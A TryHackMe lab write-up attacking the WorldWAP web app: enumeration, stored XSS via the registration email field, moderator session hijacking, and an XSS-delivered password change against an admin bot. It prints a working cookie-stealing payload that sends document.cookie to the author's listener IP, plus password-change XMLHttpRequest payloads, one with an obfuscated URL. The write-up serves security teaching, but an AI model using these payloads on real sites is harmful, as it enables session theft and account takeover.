---
title: "What's Your Name"
ctf: "TryHackMe"
category: "machine"
date: "2026-11-30"
description: "Working through WorldWAP: registration-based stored XSS, moderator session hijacking, and an admin password change through the chat bot."
tags: ["Web", "XSS", "Session Hijacking", "CSRF"]
---

> Flag text and session-cookie values are redacted in the screenshots. The replacement password used in the payloads is a value I chose during the lab.

This machine took me through a chain of client-side attacks against WorldWAP. I started with the registration flow, used stored XSS to capture a moderator's session, and then explored the chat application from that account. The final step was getting the admin bot to submit a password-change request.

The route was not direct. Virtual-host enumeration, directory enumeration, default phpMyAdmin credentials, and attempts to capture the admin's cookie did not get me further. Those attempts helped narrow the focus back to the application itself.

## 1. Initial enumeration

### Nmap results

The scan identified two open TCP ports:

| Port | Service | Version |
| --- | --- | --- |
| 22 | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 |
| 80 | HTTP | Apache httpd 2.4.41 on Ubuntu |

The HTTP service redirected to `/public/html/`. Nmap also reported that the `PHPSESSID` cookie did not have the `HttpOnly` flag set. That became relevant when I tested whether JavaScript could read the moderator's session cookie.

The OS guesses were inconclusive: Nmap warned that it could not find both an open and a closed port. I treated those guesses as uncertain and focused on the web application.

<details>
<summary>Full recorded Nmap output</summary>

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 b6:5e:2a:6b:47:24:be:b9:03:52:90:38:2e:a5:4a:47 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDuT2c9RLg5Djb9k7EqNcY9jxefkrTLdFz1S/pvkeUg/dGLToA6paon8oGLCoEHKVL0cX9sv8iw2vjFl+CN5hCyLnxBnTphMkpg/4ldtMj3iK90MbqCc8TWybs5Ez/+dO41/U0gEtPnnK4L/WNpbEe5mm/sqkL5ctxznBm8YJukC5W/pI6nDidUK/0o3zV8RTob06CSzl8e5qN7/GLk00NEfYfAHpibZr4RZvKYl5iQYcvecgt2967rdx5xVfzH8dz1tNnrSOQm26K+DzCyjLajKfgBB71t7fMUzNdN01AOvZhM+vfZ0TflARVlNPLZ7IfnarVX94Q5qanmkGoGBYXVVBzLQB9ltgSf8L4jJ+CZEEDK70C6b51ibr4xVx5oX+B6Gl6kNlbjtPF1xgCmTJaa88LqQNgRQZETdJkkWnKZc7KTaVmdtdBZrx12W/Njg6WUJb7Ll0xjMvdgIKg4v63obt0T1ixDhZysWSFBaZEDQ1SAfkE4IdzgmnL7s+BmQjM=
|   256 39:05:1b:47:a5:35:80:a2:26:74:33:2b:71:0b:e1:0b (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBA3eKyNkh1bny31XN0vXBKSgzuFRhgSOJOQxSa6oVMB2bh24UTGEqmYUS0+Tq9aYwU4Snie4dcJ8B57U0tAP1/I=
|   256 2b:29:87:a8:80:77:5e:04:ce:02:fa:37:1f:72:72:3d (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINdmMv+CHb/0JA8Pse0SeWyQjS3CR2ZobMlGMEqlvtTI


80/tcp open  http    syn-ack ttl 62 Apache httpd 2.4.41 ((Ubuntu))
| http-title: Welcome
|_Requested resource was /public/html/
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.41 (Ubuntu)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|phone
Running (JUST GUESSING): Linux 5.X|6.X|4.X (96%), Google Android 10.X|11.X|12.X|9.X (93%)
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:linux:linux_kernel:6 cpe:/o:linux:linux_kernel:4 cpe:/o:google:android:10 cpe:/o:google:android:11 cpe:/o:google:android:12 cpe:/o:google:android:9
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 5.14 - 6.8 (96%), Linux 4.15 - 5.19 (96%), Linux 4.15 (95%), Linux 5.4 - 5.15 (95%), Android 10 - 12 (Linux 4.14 - 4.19) (93%), Android 10 - 11 (Linux 4.9 - 4.14) (92%), Android 9 - 11 (Linux 4.9 - 4.14) (92%), Linux 2.6.32 (92%), Linux 3.1 - 3.2 (92%), Linux 3.11 (92%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=11/22%OT=22%CT=%CU=34404%PV=Y%DS=3%DC=T%G=N%TM=6B02E2E0%P=x86_64-pc-linux-gnu)
SEQ(SP=FC%GCD=1%ISR=110%TI=Z%CI=Z%II=I%TS=A)
SEQ(SP=FD%GCD=1%ISR=10B%TI=Z%CI=Z%II=I%TS=A)
OPS(O1=M4E8ST11NW7%O2=M4E8ST11NW7%O3=M4E8NNT11NW7%O4=M4E8ST11NW7%O5=M4E8ST11NW7%O6=M4E8ST11)
WIN(W1=F4B3%W2=F4B3%W3=F4B3%W4=F4B3%W5=F4B3%W6=F4B3)
ECN(R=Y%DF=Y%T=40%W=F507%O=M4E8NNSNW7%CC=Y%Q=)
T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)
T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)
U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)
IE(R=Y%DFI=N%T=40%CD=S)

```

</details>

## 2. Exploring the web application

### Registration and the first login attempt

The main page at `http://worldwap.thm/public/html/` looked like a static landing page, with a registration option.

![WorldWAP landing page](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122181630.png>)

I registered an account and tried to log in with those credentials. The application responded with **“User not verified.”**

![Login attempt rejected because the account was not verified](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122183201.png>)

The login page also pointed to a separate hostname, `login.worldwap.thm`, for logging in after registration.

![Page directing registered users to login.worldwap.thm](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122182240.png>)

### Finding the login endpoint

I added `login.worldwap.thm` to my hosts file and visited it. The page appeared blank.

![Blank page at the login subdomain](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122182635.png>)

Checking the source revealed a comment mentioning `login.php` and an unfinished redirect:

![Page-source comment mentioning login.php](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122182720.png>)

Opening `http://login.worldwap.thm/login.php` directly brought up a login form.

![Login form at login.worldwap.thm/login.php](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122182808.png>)

I tried the account I had registered earlier, but this form returned **“Invalid username or password.”** At the time, I wondered whether the two login pages used different databases. That was a possibility, not something I confirmed.

![Registered credentials rejected by the separate login form](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122183018.png>)

## 3. Enumeration attempts that did not lead further

### Virtual-host fuzzing

I used my virtual-host fuzzing script against `worldwap.thm`, filtering out responses with a size of 70 bytes.

```text
┌──(kali㉿kali)-[~/Desktop/thm]
└─$ ~/Tools/vhost_fuzz.sh worldwap.thm /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt http://worldwap.thm 70

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://worldwap.thm
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt
 :: Header           : User-Agent: PENTEST
 :: Header           : Host: FUZZ.worldwap.thm
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 70
________________________________________________

:: Progress: [19966/19966] :: Job [1/1] :: 3125 req/sec :: Duration: [0:00:10] :: Errors: 0 ::


```

The run finished without finding another useful virtual host.

### Directory enumeration

I also ran `dirsearch` against the main hostname.

```text
──(kali㉿kali)-[~/Desktop/thm]
└─$ dirsearch -u http://worldwap.thm
/usr/lib/python3/dist-packages/dirsearch/dirsearch.py:23: DeprecationWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html
  from pkg_resources import DistributionNotFound, VersionConflict

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: php, aspx, jsp, html, js | HTTP method: GET | Threads: 25 | Wordlist size: 11460

Output File: /home/kali/Desktop/thm/reports/http_worldwap.thm/_26-11-22_08-06-55.txt

Target: http://worldwap.thm/

[08:06:55] Starting:
[08:06:57] 403 -  277B  - /.ht_wsr.txt
[08:06:57] 403 -  277B  - /.htaccess.bak1
[08:06:57] 403 -  277B  - /.htaccess.orig
[08:06:57] 403 -  277B  - /.htaccess.save
[08:06:57] 403 -  277B  - /.htaccess.sample
[08:06:57] 403 -  277B  - /.htaccess_extra
[08:06:57] 403 -  277B  - /.htaccess_orig
[08:06:57] 403 -  277B  - /.htaccessBAK
[08:06:57] 403 -  277B  - /.htaccess_sc
[08:06:57] 403 -  277B  - /.htaccessOLD2
[08:06:57] 403 -  277B  - /.htaccessOLD
[08:06:57] 403 -  277B  - /.htm
[08:06:57] 403 -  277B  - /.html
[08:06:57] 403 -  277B  - /.htpasswd_test
[08:06:57] 403 -  277B  - /.httr-oauth
[08:06:57] 403 -  277B  - /.htpasswds
[08:06:57] 403 -  277B  - /.php
[08:07:06] 301 -  310B  - /api  ->  http://worldwap.thm/api/
[08:07:06] 200 -    0B  - /api/
[08:07:14] 301 -  317B  - /javascript  ->  http://worldwap.thm/javascript/
[08:07:15] 200 -    0B  - /logs.txt
[08:07:19] 301 -  317B  - /phpmyadmin  ->  http://worldwap.thm/phpmyadmin/
[08:07:19] 200 -    3KB - /phpmyadmin/doc/html/index.html
[08:07:20] 301 -  313B  - /public  ->  http://worldwap.thm/public/
[08:07:21] 200 -  490B  - /public/
[08:07:21] 200 -    3KB - /phpmyadmin/
[08:07:21] 200 -    3KB - /phpmyadmin/index.php
[08:07:22] 403 -  277B  - /server-status/
[08:07:22] 403 -  277B  - /server-status

```

The results included `/api/`, `/logs.txt`, `/public/`, and `/phpmyadmin/`. I checked the phpMyAdmin page with default credentials, but that did not lead anywhere. Both `/api/` and `/logs.txt` appeared empty, and I did not find a useful comment in the log file.

With those paths exhausted, I returned to the registration flow.

## 4. Stored XSS in registration

### The moderator-review clue

One detail I had missed was the message on the registration page: submitted details would be reviewed by the site moderator.

![Registration form explaining that details will be reviewed by a moderator](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122185643.png>)

That gave me a reason to test stored XSS. If the application displayed my submitted details to the moderator without handling them safely, the moderator's browser might execute the payload.

### Submitting the cookie-capture payload

I submitted this payload in the **Email** field:

```html
<img src=x onerror="window.location='http://192.168.167.100:4444/?'+document.cookie">
```

The broken image triggers `onerror`. The handler redirects the browser to my listener and appends the value of `document.cookie` to the request URL. The address `192.168.167.100:4444` was my listener during this solve.

![Registration form with the XSS payload in the Email field](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122193122.png>)

The listener shown in the capture was:

```bash
nc -lvnp 4444
```

It received an HTTP request containing a `PHPSESSID` cookie.

![Netcat receiving the moderator's session cookie](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122193202.png>)

### Reusing the moderator's session

I replaced the `PHPSESSID` value for the login site with the captured value using the browser's cookie storage.

![Browser developer tools showing the replaced PHPSESSID cookie](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122193333.png>)

Using that session gave me access to the moderator dashboard at `login.worldwap.thm/profile.php`. This was also where I obtained the first flag.

![WorldWAP dashboard accessed as Moderator](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122193604.png>)

## 5. Investigating the chat application

### Finding the admin bot

The moderator dashboard linked to a chat application. Other users were listed, but I could only chat with the **Admin Bot**, so that became the next target.

![Chat application showing the Admin Bot and other listed users](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122194843.png>)

### Testing XSS in chat

I started with a basic XSS test. The alert appeared, showing that JavaScript could execute in the chat page.

![JavaScript alert displaying 1 on the chat page](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122195303.png>)

I then tried to reuse the cookie-capture approach against the admin. The chat screenshot below records one of those attempts.

![Cookie-capture attempt rendered in the chat conversation](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122195413.png>)

I tried several basic payloads, but did not capture the admin's cookie. The alert demonstrated execution in my browser; it did not, by itself, establish what the admin bot executed or why cookie capture failed.

## 6. Getting the admin bot to change its password

### Finding the password-change page

Back on the dashboard, I found the **Change Password** page. It stated that the feature worked only for users logged in as an admin.

![Password-change form restricted to admin users](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122195920.png>)

I could not use it directly as the moderator. After more unsuccessful attempts, I changed direction: instead of trying to read the admin's cookie, I would try to make the admin bot use its existing privileges to submit the password change.

### Adapting the request-forgery idea

I referred back to an `XMLHttpRequest` example from TryHackMe's CSRF room. The example showed how JavaScript could submit a state-changing request, which I adapted for WorldWAP's password-change endpoint.

![TryHackMe CSRF-room example used as the starting point for the request](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122200339.png>)

To identify the password parameter, I inspected the request in Burp. It was a POST to `/change_password.php`, with the new password carried in `new_password`.

![Burp request showing the new_password parameter](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122201026.png>)

### First payload: no successful password change

My first version sent only the new password:

```js
<script>
    var xhr = new XMLHttpRequest();
    xhr.open('POST', 'http://login.worldwap.thm/change_password.php', true);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.send('new_password=admin123');
</script>
```

I sent it through the chat, but this attempt did not produce a successful password change.

![Chat after sending the initial password-change payload](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122201452.png>)

### Revised payload

I modified the payload in several places:

- Added `action=execute` to the POST body.
- Added the `X-Requested-With: XMLHttpRequest` header.
- Used `atob()` to decode the endpoint URL from Base64.
- Added a response handler that displayed an alert when the request completed with HTTP 200.

```js
<script>
var xhr = new XMLHttpRequest();
xhr.open('POST', atob('aHR0cDovL2xvZ2luLndvcmxkd2FwLnRobS9jaGFuZ2VfcGFzc3dvcmQucGhw'), true);
xhr.setRequestHeader("X-Requested-With", "XMLHttpRequest");
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.onreadystatechange = function () {
if (xhr.readyState === XMLHttpRequest.DONE && xhr.status === 200) {
alert("Action executed!");
}
};
xhr.send('action=execute&new_password=admin123');
</script>
```

The revised payload produced the **“Action executed!”** alert.

![Alert displayed by the revised payload's HTTP 200 response handler](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122202102.png>)

The added parameter or header may explain why the first version failed, but I changed multiple things together. I did not isolate which change was necessary. The alert itself only reports HTTP 200; the admin dashboard in the next screenshot is the evidence that I reached the intended account.

### Admin access and the final flag

I sent the revised payload to the Admin Bot through the chat. After the **“Action executed!”** alert appeared, I logged in to the admin account using the new password, `admin123`. This gave me access to the admin dashboard, where I obtained the final flag.

![WorldWAP dashboard accessed as Admin, with the final flag redacted](<../../assets/writeups/thm-whats-your-name/Pasted image 20261122202230.png>)

## Conclusion

This machine kept bringing me back to client-side behavior. The registration form gave me a path to the moderator through stored XSS and session hijacking. From there, the chat bot provided a way to attempt an authenticated password change as the admin, without first obtaining its cookie.

My final approach was inspired by the CSRF-room example, but the payload delivery here relied on the chat's XSS. The recorded sequence supports that combined attack chain; I did not separately demonstrate a standalone cross-site CSRF attack.

The useful turning point was changing the question from “How can I steal the admin's session?” to “What can I make the admin's browser do with the session it already has?”
